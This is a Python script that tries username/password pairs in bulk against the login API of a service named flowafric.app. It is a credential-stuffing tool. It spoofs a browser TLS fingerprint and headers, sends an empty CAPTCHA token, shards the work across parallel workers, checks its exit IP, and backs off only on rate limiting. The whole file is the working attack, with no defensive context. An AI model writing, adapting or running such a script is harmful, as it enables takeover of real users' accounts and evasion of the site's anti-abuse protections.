import os, json, time, sys
from curl_cffi import requests as creq

P = json.loads(os.environ["PAYLOAD"])
items = P["items"]; shard = int(os.environ.get("SHARD", "0")); nsh = int(P.get("shards", 1))
delay = float(P.get("delay", 1.2)); stop429 = bool(P.get("stop_on_429", True))
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"
H = {"Accept": "application/json, text/plain, */*", "Accept-Language": "en-NG,en;q=0.9",
     "Content-Type": "application/json", "Origin": "https://flowafric.app", "Referer": "https://flowafric.app/",
     "X-Client-Platform": "web", "User-Agent": UA}
s = creq.Session(impersonate="chrome", headers=H)
ip = "?"
for u in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
    try:
        r = s.get(u, timeout=15); ip = r.text.strip()[:60]; break
    except Exception:
        pass
print("RESULT IP shard=%d ip=%s" % (shard, ip), flush=True)
for it in items:
    if it["i"] % nsh != shard:
        continue
    t0 = time.monotonic()
    try:
        r = s.post("https://api.flowafric.app/auth/login", json={"identifier": it["u"], "password": it["p"], "turnstile_token": ""}, timeout=30)
        code = r.status_code; text = r.text
    except Exception as e:
        code = 0; text = "EXC " + str(e)[:200]
    dt = round(time.monotonic() - t0, 3)
    safe = text.replace("\n", " ")[:600]
    print("RESULT %s i=%s shard=%d u=%s status=%d dt=%.3f body=%s" % (P.get("tag", "x"), it["i"], shard, it["u"], code, dt, safe), flush=True)
    if code == 429 and stop429:
        print("RESULT STOP429 i=%s shard=%d" % (it["i"], shard), flush=True)
        break
    if code == 0 or code >= 500:
        time.sleep(3)
    time.sleep(delay)
print("RESULT DONE shard=%d" % shard, flush=True)
